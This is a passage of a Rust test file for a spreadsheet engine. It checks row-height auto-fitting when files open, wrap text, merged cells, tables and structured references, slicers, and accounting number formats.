    let b64 = r["base64"].as_str().unwrap().to_string();
    s.execute("file.open", json!({"name": "x.xlsx", "base64": b64})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "C1"})).unwrap()["formula"], "=SUM(B1#)");
    assert_eq!(s.doc().unwrap().wb.names[0].formula, "Sheet1!$B$1#");
    assert_eq!((v(&s, "C1"), v(&s, "C2")), (Value::Number(10.0), Value::Number(4.0)));
}

/// Fixture for the open-time row fit (issue #833): `row_info` = (size, custom, hidden) for
/// row 5 (index 4), `None` = no row entry at all. Cell A5 = "plain big bold" — whole-cell
/// font 20pt with `big_font`, plain 11pt without (a tall plain row's fit removes its entry).
/// 11pt cell in A1 for contrast rows. Built with the model API, never through commands —
/// commands would auto-fit the rows — and exported with `write_xlsx`, which omits `ht` for
/// rows without a size: exactly the bug's input.
fn big_font_workbook(row_info: Option<(f32, bool, bool)>, big_font: bool) -> Vec<u8> {
    let mut wb = gridcraft_model::Workbook::new();
    let big = wb.styles.derive(gridcraft_model::StyleId::DEFAULT, |s| s.font.size = 20.0);
    let sh = wb.sheet_mut(0).unwrap();
    sh.set_value(CellRef::new(0, 0), Value::text("small"));
    sh.set_value(CellRef::new(4, 0), Value::text("plain big bold"));
    if big_font {
        sh.set_style(CellRef::new(4, 0), big);
    }
    if let Some((size, custom, hidden)) = row_info {
        let e = sh.rows.entry(4).or_default();
        e.size = Some(size);
        e.custom = custom;
        e.hidden = hidden;
    }
    gridcraft_xlsx::write_xlsx(&wb).unwrap()
}

#[test] // A — the issue's repro
fn open_grows_default_height_rows_to_their_font() {
    let default_h = gridcraft_model::Workbook::new().active().unwrap().row_height(0);
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "bigfont.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(None, true))})).unwrap();
    let h = s.doc().unwrap().wb.active().unwrap().row_height(4);
    assert!(h >= 30.0, "20pt cell must grow its default-height row on open, got {h}");
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(0), default_h, "11pt row stays default");
}

#[test]
fn line_breaks_grow_a_row_only_when_the_cell_wraps() {
    // Excel: a cell holding "a\nb" with Wrap Text off displays on one line and AutoFit gives a
    // one-line row; with Wrap Text on it gets one line per break.
    // Typing a break (Alt+Enter) turns wrap on, as in Excel, so the unwrapped case comes from a
    // file, built with the model API and exported without row heights.
    let text = "first line\n\n\nfourth line";
    let bytes = {
        let mut wb = gridcraft_model::Workbook::new();
        let sh = wb.sheet_mut(0).unwrap();
        sh.set_value(CellRef::new(1, 1), Value::text(text));
        gridcraft_xlsx::write_xlsx(&wb).unwrap()
    };
    let default_h = gridcraft_model::Workbook::new().active().unwrap().row_height(1);
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "notes.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(1), default_h, "an unwrapped multi-line cell keeps the default row height on open");
    // Turning wrap on lays the text out over its lines and the row grows to hold them.
    s.execute("home.wrapText", json!({"range": "B2", "on": true})).unwrap();
    let wrapped_h = s.doc().unwrap().wb.active().unwrap().row_height(1);
    assert!(wrapped_h > default_h * 2.5, "wrapped four-line text grows the row, got {wrapped_h} vs default {default_h}");
    // Turning it off again returns the row to one line.
    s.execute("home.wrapText", json!({"range": "B2", "on": false})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(1), default_h, "wrap off: back to a one-line row");
    // Entering a break by hand wraps the cell (Alt+Enter), so that row does grow.
    s.execute("cell.set", json!({"cell": "D4", "input": text})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().row_height(3) > default_h * 2.5, "typed line breaks turn wrap on and grow the row");
}

#[test]
fn wrapped_values_only_grow_rows_when_displayed_as_text() {
    let mut wb = gridcraft_model::Workbook::new();
    let wrap = wb.styles.derive(gridcraft_model::StyleId::DEFAULT, |s| s.align.wrap = true);
    let date = wb.styles.derive(wrap, |s| s.num_fmt = gridcraft_model::NumFmt::new("mm/dd/yyyy"));
    let sh = wb.sheet_mut(0).unwrap();
    sh.cols.entry(0).or_default().set_size(Some(75.0));
    sh.set_value(CellRef::new(0, 0), Value::number(46_363.0));
    sh.set_style(CellRef::new(0, 0), date);
    sh.set_value(CellRef::new(1, 0), Value::text("12/07/2026 continued as text"));
    sh.set_style(CellRef::new(1, 0), wrap);
    let bytes = gridcraft_xlsx::write_xlsx(&wb).unwrap();

    let mut s = Session::new();
    s.execute("file.open", json!({"name": "fit.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let default = sh.default_row_height;
    assert_eq!(sh.row_height(0), default, "a wrapped date fits one line on open");
    assert!(sh.row_height(1) > default, "text still grows its row on open");

    s.execute("home.columnWidth", json!({"cols": "A:A", "width": 26})).unwrap();
    for (cell, input) in [("A3", "100000"), ("A4", "TRUE"), ("A5", "=1/0"), ("A6", r#"=REPT("wide text ",4)"#)] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    s.execute("home.wrapText", json!({"range": "A3:A6", "on": true})).unwrap();
    s.execute("home.rowHeight", json!({"rows": "1:6", "height": 90})).unwrap();
    s.execute("home.autofitRowHeight", json!({"rows": "1:6"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    for row in [0, 2, 3, 4] {
        assert_eq!(sh.row_height(row), default, "row {} holds a one-line value", row + 1);
    }
    for row in [1, 5] {
        assert!(sh.row_height(row) > default, "row {} holds wrapped text", row + 1);
    }
}

#[test] // B — Review Focus 1
fn open_keeps_custom_height_rows() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "custom.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(Some((25.0, true, false)), true))}))
        .unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(4), 25.0, "custom-height rows are left alone on open");
}

#[test] // C — Review Focus 2 (Some→Some: the fit shrinks the row, the clamp keeps the taller height)
fn open_never_shrinks_taller_auto_rows() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "tall.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(Some((60.0, false, false)), true))}))
        .unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(4), 60.0, "open is grow-only: a 60px auto-height row keeps its height");
}

#[test] // C′ — Review Focus 2 (Some→None: a plain tall row's entry is removed by the fit, the clamp restores it)
fn open_restores_height_of_plain_rows_the_fit_removed() {
    let mut s = Session::new();
    s.execute(
        "file.open",
        json!({"name": "tall-plain.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(Some((60.0, false, false)), false))}),
    )
    .unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(4), 60.0, "a tall plain row keeps its height after the fit removes its entry");
}

#[test] // D — Review Focus 5
fn open_fitting_keeps_hidden_rows_hidden() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "hidden.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(Some((20.0, false, true)), true))}))
        .unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let info = sh.rows.get(&4).unwrap();
    assert!(info.size.is_some_and(|h| h >= 20.0), "hidden row grows or keeps its height, got {:?}", info.size);
    assert!(info.hidden, "fitting a hidden row must not unhide it");
}

#[test] // E — Review Focus 4
fn open_leaves_plain_workbooks_untouched() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "plain.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(None, false))})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.rows.get(&0).is_none_or(|i| i.size.is_none()), "11pt default rows get no height entry");
    assert!(sh.rows.values().all(|i| i.size.is_none()), "no row gains a height entry");
}

/// Merged cells never auto-fit their rows, like Excel (issue #1605): a wrapped merged
/// header keeps the default height instead of growing to its column-A wrap width, while an
/// unmerged wrapped cell in the same sheet still fits.
#[test]
fn autofit_skips_merged_cells() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "This is a long sentence that should wrap across the merged width of five columns"}))
        .unwrap();
    s.execute("home.mergeCells", json!({"range": "A1:E1"})).unwrap();
    s.execute("home.wrapText", json!({"range": "A1:E1", "on": true})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "This is a long sentence that should wrap across the merged width of five columns"}))
        .unwrap();
    s.execute("home.wrapText", json!({"range": "A3", "on": true})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.rows.get(&0).is_none_or(|i| i.size.is_none()), "merged wrap must not auto-fit row 1, got {:?}", sh.rows.get(&0));
    assert!(sh.rows.get(&2).is_some_and(|i| i.size.is_some_and(|h| h > 15.0)), "unmerged wrap still fits its row");
    // The save writes no height for the merged row.
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let bytes = crate::io::base64_decode(r["base64"].as_str().unwrap()).unwrap();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(&mut zip.by_name("xl/worksheets/sheet1.xml").unwrap(), &mut xml).unwrap();
    let row1 = xml.split("<row").skip(1).map(|r| format!("<row{r}")).find(|r| r.starts_with("<row r=\"1\"")).unwrap();
    assert!(!row1.split('>').next().unwrap().contains("ht="), "merged row 1 must be saved without ht, got {row1}");
    assert!(xml.contains("<mergeCell ref=\"A1:E1\"/>"), "the merge itself is saved");
}

#[test]
fn open_fits_big_font_rows_from_the_font_not_the_sheet_default() {
    // Excel saves a sheet whose rows hold 16pt text with a 21pt (28px) default row height and no
    // `ht` on rows of that height. Those rows already fit their font: they open at about 28px,
    // not scaled up again by 16/11 to 41px.
    let mut wb = gridcraft_model::Workbook::new();
    let big = wb.styles.derive(gridcraft_model::StyleId::DEFAULT, |s| s.font.size = 16.0);
    let sh = wb.sheet_mut(0).unwrap();
    sh.default_row_height = 28.0;
    sh.set_value(CellRef::new(4, 0), Value::text("SANTANDER"));
    sh.set_style(CellRef::new(4, 0), big);
    let bytes = gridcraft_xlsx::write_xlsx(&wb).unwrap();
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "tall-default.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.default_row_height, 28.0);
    let h = sh.row_height(4);
    assert!((28.0..30.0).contains(&h), "a 16pt row on a 28px-default sheet opens at about 28px, got {h}");
}

#[test]
fn tables_and_structured_refs() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Qty"], ["x", 2], ["y", 5]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3"})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "=SUM(Table1[Qty])"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Number(7.0));
    s.execute("table.totalRow", json!({"on": true, "table": "Table1"})).unwrap();
    assert_eq!(v(&s, "B4"), Value::Number(7.0));
}

#[test]
fn deleting_all_table_data_keeps_a_blank_body_through_undo_and_xlsx() {
    let mut s = s();
    // Synthetic workbook with distinct cells on both sides of the deleted row boundary.
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Amount"], ["a", 10], ["b", 20], ["c", 30]]})).unwrap();
    s.execute(
        "range.setValues",
        json!({"range": "C2", "values": [["SIDE2", "FAR2"], ["SIDE3", "FAR3"], ["SIDE4", "FAR4"], ["SIDE5", "FAR5"], ["SIDE6", "FAR6"]]}),
    )
    .unwrap();
    s.execute("insert.table", json!({"range": "A1:B4", "header": true, "name": "Orders"})).unwrap();
    s.execute("table.totalRow", json!({"table": "Orders", "on": true})).unwrap();
    s.execute("table.totalFunction", json!({"table": "Orders", "column": "Amount", "function": "sum"})).unwrap();
    s.execute("cell.set", json!({"cell": "A6", "input": "BELOW6"})).unwrap();
    s.execute("home.fillColor", json!({"range": "A2", "color": "#FF0000"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Report"})).unwrap();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["=SUM(Orders[Amount])"], ["=ROWS(Orders[Amount])"], ["=Orders[[#Totals],[Amount]]"]]}),
    )
    .unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();

    let report = |session: &Session| {
        let sh = session.doc().unwrap().wb.sheet(1).unwrap();
        std::array::from_fn::<_, 3, _>(|row| sh.value(CellRef::new(row as u32, 0)))
    };
    let assert_empty_body = |session: &Session| {
        let wb = &session.doc().unwrap().wb;
        let sh = wb.sheet(0).unwrap();
        let table = &sh.tables[0];
        assert_eq!(sh.tables.len(), 1);
        assert_eq!(table.name, "Orders");
        assert_eq!(table.range.a1(), "A1:B3");
        assert_eq!(table.data_range().unwrap().a1(), "A2:B2");
        assert!(table.filter_button && table.totals_row);
        let value = |cell| sh.value(CellRef::parse(cell).unwrap());
        for cell in ["A2", "B2", "A5", "A6", "C5", "C6", "D5", "D6"] {
            assert!(value(cell).is_empty(), "{cell}");
        }
        for (cell, expected) in
            [("A3", "Total"), ("A4", "BELOW6"), ("C2", "SIDE2"), ("C3", "SIDE5"), ("C4", "SIDE6"), ("D2", "FAR2"), ("D3", "FAR5"), ("D4", "FAR6")]
        {
            assert_eq!(value(cell), Value::text(expected), "{cell}");
        }
        assert_eq!(wb.styles.get(sh.style_id(CellRef::new(1, 0))).fill, gridcraft_model::Fill::solid(gridcraft_model::Color::Rgb(0xFF0000)));
        assert_eq!(sh.input_text(CellRef::new(2, 1)), "=SUBTOTAL(109,Orders[Amount])");
        assert_eq!(value("B3"), Value::Number(0.0));
        assert_eq!(report(session), [0.0, 1.0, 0.0].map(Value::Number));
    };

    assert_eq!(report(&s), [60.0, 3.0, 60.0].map(Value::Number));
    s.execute("home.deleteRows", json!({"rows": "2:4"})).unwrap();
    assert_empty_body(&s);
    let bytes = crate::io::save_bytes(&s.doc().unwrap().wb, "orders.xlsx").unwrap();
    let mut xml = String::new();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&bytes)).unwrap();
    std::io::Read::read_to_string(&mut zip.by_name("xl/tables/table1.xml").unwrap(), &mut xml).unwrap();
    assert!(xml.contains(r#"<autoFilter ref="A1:B2""#), "{xml}");
    let mut reopened = Session::new();
    reopened.execute("file.open", json!({"name": "orders.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_empty_body(&reopened);

    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(report(&s), [60.0, 3.0, 60.0].map(Value::Number));
    assert_eq!(v(&s, "C3"), Value::text("SIDE3"));
    assert_eq!(v(&s, "A6"), Value::text("BELOW6"));
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().tables[0].range.a1(), "A1:B5");
    s.execute("home.deleteRows", json!({"rows": "3:3"})).unwrap();
    assert_eq!(report(&s), [40.0, 2.0, 40.0].map(Value::Number));
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("home.deleteRows", json!({"rows": "1:5"})).unwrap();
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().tables.is_empty());
    assert_eq!(v(&s, "A1"), Value::text("BELOW6"));
    assert_eq!(report(&s), std::array::from_fn(|_| Value::Error(gridcraft_core::CellError::Ref)));
}

#[test]
fn structured_refs_to_columns_with_edge_spaces() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Qty "], ["a", 2], ["b", 3]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "hasHeaders": true})).unwrap();
    s.execute("table.totalRow", json!({"on": true, "table": "Table1"})).unwrap();
    assert_eq!(v(&s, "B4"), Value::Number(5.0));
    for (cell, input) in [
        ("F1", "=SUM(Table1[Qty ])"),
        ("F2", "=Table1[[#Totals],[Qty ]]"),
        ("F3", "=SUBTOTAL(109,Table1[Qty ])"),
        ("F4", "=SUM(Table1[[Qty ]])"),
        ("F5", "=SUM(Table1[Qty])"),
        ("C2", "=Table1[@[Qty ]]*10"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    let n = Value::Number;
    assert_eq!([v(&s, "F1"), v(&s, "F2"), v(&s, "F3"), v(&s, "F4")], [n(5.0), n(5.0), n(5.0), n(5.0)]);
    assert_eq!(v(&s, "F5"), Value::Error(gridcraft_core::CellError::Ref));
    assert_eq!(v(&s, "C2"), n(20.0));
    assert_eq!(s.execute("cell.get", json!({"cell": "F3"})).unwrap()["formula"], "=SUBTOTAL(109,Table1[[Qty ]])");

    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let b64 = r["base64"].as_str().unwrap().to_string();
    s.execute("file.open", json!({"name": "x.xlsx", "base64": b64})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "F3"})).unwrap()["formula"], "=SUBTOTAL(109,Table1[[Qty ]])");
    assert_eq!([v(&s, "F1"), v(&s, "F2"), v(&s, "F3")], [n(5.0), n(5.0), n(5.0)]);
}

#[test]
fn changing_the_font_name_drops_the_old_fonts_charset_and_family() {
    let mut s = s();
    {
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let arabic = wb.styles.derive(gridcraft_model::StyleId::DEFAULT, |st| {
            st.font.name = "Traditional Arabic".into();
            st.font.charset = Some(178);
            st.font.family = Some(1);
        });
        wb.sheet_mut(0).unwrap().set_style(CellRef::parse("A1").unwrap(), arabic);
    }
    s.execute("home.fontName", json!({"range": "A1", "name": "Arial"})).unwrap();
    let d = s.doc().unwrap();
    let font = &d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse("A1").unwrap())).font;
    assert_eq!((font.name.as_str(), font.charset, font.family), ("Arial", None, None));
}

#[test]
fn table_rename_keeps_a_defined_name_with_the_same_name() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Qty"], [7]]})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "100"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:A2", "header": true, "name": "Data"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Data", "refersTo": "=Sheet1!$D$1"})).unwrap();
    s.execute("cell.set", json!({"cell": "E1", "input": "=Data"})).unwrap();
    s.execute("cell.set", json!({"cell": "F1", "input": "=SUM(Data[Qty])"})).unwrap();
    s.execute("table.rename", json!({"table": "Data", "name": "Later"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "E1"})).unwrap()["formula"], "=Data");
    assert_eq!(s.execute("cell.get", json!({"cell": "F1"})).unwrap()["formula"], "=SUM(Later[Qty])");
    assert_eq!((v(&s, "E1"), v(&s, "F1")), (Value::Number(100.0), Value::Number(7.0)));
}

/// A workbook name that reads a same-named workbook name keeps reading it when the table is renamed.
#[test]
fn table_rename_keeps_a_workbook_name_reading_a_same_named_name() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Qty"], [7]]})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "100"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:A2", "header": true, "name": "Data"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Data", "refersTo": "=Sheet1!$D$1"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Twice", "refersTo": "=Data*2"})).unwrap();
    s.execute("table.rename", json!({"table": "Data", "name": "Later"})).unwrap();
    let twice = s.doc().unwrap().wb.names.iter().find(|n| n.name == "Twice").map(|n| n.formula.clone());
    assert_eq!(twice.as_deref(), Some("Data*2"));
}

#[test]
fn table_names_are_limited_to_255_characters() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Qty"], [7]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:A2", "header": true, "name": "Original"})).unwrap();

    let name_255 = "ع".repeat(255);
    s.execute("table.rename", json!({"table": "Original", "name": name_255})).unwrap();
    assert!(s.doc().unwrap().wb.table(&"ع".repeat(255)).is_some());

    let name_256 = "ع".repeat(256);
    let error = s.execute("table.rename", json!({"table": &"ع".repeat(255), "name": name_256})).unwrap_err();
    assert!(error.to_string().contains("not valid"), "{error}");
    assert!(s.doc().unwrap().wb.table(&"ع".repeat(255)).is_some());

    let name_200 = "ع".repeat(200);
    s.execute("table.rename", json!({"table": &"ع".repeat(255), "name": name_200})).unwrap();
    assert!(s.doc().unwrap().wb.table(&"ع".repeat(200)).is_some());
}

#[test]
fn slicer_finds_a_named_table_on_another_sheet() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Region", "Qty"], ["East", 2], ["West", 5]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "name": "Sales"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Report"})).unwrap();
    let report = s.doc().unwrap().wb.sheet_index("Report").unwrap();
    assert_eq!(s.doc().unwrap().wb.active_sheet(), report);

    // With another sheet active, `table` still names the table, and the slicer goes on the table's sheet.
    let r = s.execute("insert.slicer", json!({"table": "Sales", "column": "Region", "at": "D2"})).unwrap();
    let id = r["slicer"].as_u64().unwrap();
    let home = s.doc().unwrap().wb.sheet_index("Sheet1").unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(home).unwrap().slicers.len(), 1);
    assert!(s.doc().unwrap().wb.sheet(report).unwrap().slicers.is_empty());
    // It filters the table: "East" leaves the East row.
    s.execute("selection.set", json!({"range": "Sheet1!A1"})).unwrap();
    s.execute("slicer.toggle", json!({"slicer": id, "value": "East"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(home).unwrap();
    assert!(!sh.is_row_hidden(1) && sh.is_row_hidden(2));

    // `at` may name the table's sheet, and a table that isn't there is named in the error.
    s.execute("home.insertSheet", json!({"name": "Notes"})).unwrap();
    s.execute("table.insertSlicer", json!({"table": "sales", "column": "Qty", "at": "Sheet1!G2"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(home).unwrap().slicers.len(), 2);
    let e = s.execute("insert.slicer", json!({"table": "Missing", "column": "Region"})).unwrap_err();
    assert!(e.to_string().contains("Missing"), "{e}");
}

#[test]
fn slicer_filters_table() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Region", "Qty"], ["East", 2], ["West", 5], ["East", 3], ["North", 1]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B5", "name": "Sales"})).unwrap();
    s.execute("selection.set", json!({"cell": "A2"})).unwrap();

    // A new slicer on the Region column filters nothing (all values selected).
    let r = s.execute("insert.slicer", json!({})).unwrap();
    let id = r["slicer"].as_u64().unwrap() as u32;
    let hidden = |s: &Session| {
        let d = s.doc().unwrap();
        let sh = d.wb.active().unwrap();
        (1..=4).filter(|row| sh.is_row_hidden(*row)).count() // data rows are sheet rows 1..=4 (0-based header at 0)
    };
    assert_eq!(hidden(&s), 0);
    {
        let d = s.doc().unwrap();
        let sh = d.wb.active().unwrap();
        assert_eq!(sh.slicers.len(), 1);
        assert_eq!(sh.slicers[0].column, "Region");
    }

    // Single-click "East": only the two East rows remain (West row 2 and North row 4 hidden).
    s.execute("slicer.toggle", json!({"slicer": id, "value": "East"})).unwrap();
    assert_eq!(hidden(&s), 2);
    {
        let d = s.doc().unwrap();
        let sh = d.wb.active().unwrap();
        assert!(sh.is_row_hidden(2) && sh.is_row_hidden(4));
        assert!(!sh.is_row_hidden(1) && !sh.is_row_hidden(3));
    }

    // Ctrl-click "West" adds it: East + West visible, only North hidden.
    s.execute("slicer.toggle", json!({"slicer": id, "value": "West", "multi": true})).unwrap();
    assert_eq!(hidden(&s), 1);

    // Clear restores everything.
    s.execute("slicer.clear", json!({"slicer": id})).unwrap();
    assert_eq!(hidden(&s), 0);
    assert!(s.doc().unwrap().wb.active().unwrap().slicers[0].selected.is_none());

    // Deleting the slicer drops it and clears its filter.
    s.execute("slicer.toggle", json!({"slicer": id, "value": "East"})).unwrap();
    assert_eq!(hidden(&s), 2);
    s.execute("slicer.delete", json!({"slicer": id})).unwrap();
    assert_eq!(hidden(&s), 0);
    assert!(s.doc().unwrap().wb.active().unwrap().slicers.is_empty());

    // A bad value is rejected, not panicked.
    assert!(s.execute("slicer.toggle", json!({"value": "Nowhere"})).is_err());
}

#[test]
fn accounting_default_currency_uses_preference_and_position() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1234.5"})).unwrap();

    let text = |s: &Session| {
        let d = s.doc().unwrap();
        crate::display::cell_text(&d.wb, d.wb.active().unwrap(), CellRef::parse("A1").unwrap())
    };

    // A damaged value loses only that setting: the other preferences load.
    let damaged: crate::Prefs =
        serde_json::from_str(r#"{"userName":"Kept","defaultAccountingCurrency":5,"accountingSymbolPosition":"JPY"}"#).unwrap();
    assert_eq!(damaged.user_name, "Kept");
    assert_eq!(damaged.default_accounting_currency, "USD");
    assert_eq!(damaged.accounting_symbol_position, "auto");
    let unknown: crate::Prefs = serde_json::from_str(r#"{"defaultAccountingCurrency":"JPY"}"#).unwrap();
    assert_eq!(unknown.default_accounting_currency, "USD");

    // Old preferences keep the historical USD default.
    let old: crate::Prefs = serde_json::from_str(r#"{"userName":"Old"}"#).unwrap();
    assert_eq!(old.default_accounting_currency, "USD");
    assert_eq!(old.accounting_symbol_position, "auto");

    s.prefs.default_accounting_currency = "EUR".into();
    s.execute("home.accounting", json!({"range": "A1"})).unwrap();
    assert!(text(&s).contains("1,234.50 €"), "{:?}", text(&s));

    // The Number Format dropdown must use the same saved preference.
    s.execute("home.numberFormat", json!({"range": "A1", "format": "Accounting"})).unwrap();
    assert!(text(&s).contains("1,234.50 €"), "{:?}", text(&s));

    // Explicit format codes must take precedence over preferences.
    s.execute("home.numberFormat", json!({"range": "A1", "code": "\"XYZ\"0.00"})).unwrap();
    assert!(text(&s).contains("XYZ"), "{:?}", text(&s));

    s.prefs.accounting_symbol_position = "before".into();
    s.execute("home.accounting", json!({"range": "A1"})).unwrap();
    assert!(text(&s).contains("€ 1,234.50"), "{:?}", text(&s));

    s.execute("home.numberFormat", json!({"range": "A1", "format": "Accounting"})).unwrap();
    assert!(text(&s).contains("€ 1,234.50"), "{:?}", text(&s));

    // Explicit symbols remain compatible with existing callers.
    s.execute("home.accounting", json!({"range": "A1", "symbol": "L"})).unwrap();
    assert!(text(&s).contains("L 1,234.50"), "{:?}", text(&s));

    let saved = serde_json::to_string(&s.prefs).unwrap();
    let restored: crate::Prefs = serde_json::from_str(&saved).unwrap();
    assert_eq!(restored.default_accounting_currency, "EUR");
    assert_eq!(restored.accounting_symbol_position, "before");
}

#[test]
fn accounting_format_takes_the_symbol_it_is_given() {
    // The command documents `symbol`; it used to be dropped, so only `$` was ever reachable
    // from the control channel (asking for lempiras, #1893, changed nothing).
    let text = |s: &Session, a: &str| {
        let d = s.doc().unwrap();
        crate::display::cell_text(&d.wb, d.wb.active().unwrap(), CellRef::parse(a).unwrap())
    };
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1234.5"})).unwrap();
    s.execute("home.accounting", json!({"range": "A1", "symbol": "L"})).unwrap();
    assert_eq!(text(&s, "A1"), " L 1,234.50 ");
    // Without a symbol it stays the default `$` format, character for character.
    s.execute("home.accounting", json!({"range": "A1"})).unwrap();
    assert_eq!(text(&s, "A1"), " $ 1,234.50 ");
    // A quote or a backslash would end the format's quoted text, and a control character would
    // reach it as-is, so those symbols are refused.
    for bad in ["\"", "\\", "\n", "L\t"] {
        assert!(s.execute("home.accounting", json!({"range": "A1", "symbol": bad})).is_err(), "{bad:?}");
    }
}

#[test]
fn table_header_formatted_as_accounting_keeps_its_text_as_the_column_name() {
    // Found by the command-sequence fuzzer: the accounting format pads text (` 172.4 `), and that
    // padded text became the column name, which the XLSX writer then put in the header cell.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[172.4, "Qty"], [1, 2]]})).unwrap();
    s.execute("home.accounting", json!({"range": "A1:B2"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B2", "header": true})).unwrap();
    let d = s.doc().unwrap();
    let t = &d.wb.sheet(0).unwrap().tables[0];
    let names: Vec<_> = t.columns.iter().map(|c| c.name.as_str()).collect();
    assert_eq!(names, ["172.4", "Qty"]);
    assert_eq!(v(&s, "A1"), Value::text("172.4"));
    reopen(&mut s);
    assert_eq!(v(&s, "A1"), Value::text("172.4"));
}

#[test]
fn a_formula_moved_into_a_table_header_becomes_its_text() {
    // Found by the command-sequence fuzzer: a formula in the header was kept while the XLSX
    // writer wrote the column name there instead. Deleting the header row used to move one there;
    // that is refused now (#3753), so the formula is entered into the header directly.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Qty"], ["x", 4], ["y", 5]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "header": true})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=1+1"})).unwrap();
    let d = s.doc().unwrap();
    let sh = d.wb.sheet(0).unwrap();
    assert_eq!(sh.cell(CellRef::new(0, 1)).and_then(|x| x.formula.clone()), None);
    let header = v(&s, "B1");
    assert_eq!(sh.tables[0].columns[1].name.as_str(), header.as_text().unwrap());
    reopen(&mut s);
    assert_eq!(v(&s, "B1"), header);
}

#[test]
fn deleting_only_a_table_header_row_is_refused() {
    // #3753: deleting row 1 made the first record the header, dropped it from the totals and
    // rewrote `Orders[Amount]` as `Orders[10]`. Like Excel, it is refused and nothing changes.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Amount"], ["a", 10], ["b", 20], ["c", 30]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B4", "header": true, "name": "Orders"})).unwrap();
    s.execute("table.totalRow", json!({"table": "Orders", "on": true})).unwrap();
    s.execute("table.totalFunction", json!({"table": "Orders", "column": "Amount", "function": "sum"})).unwrap();
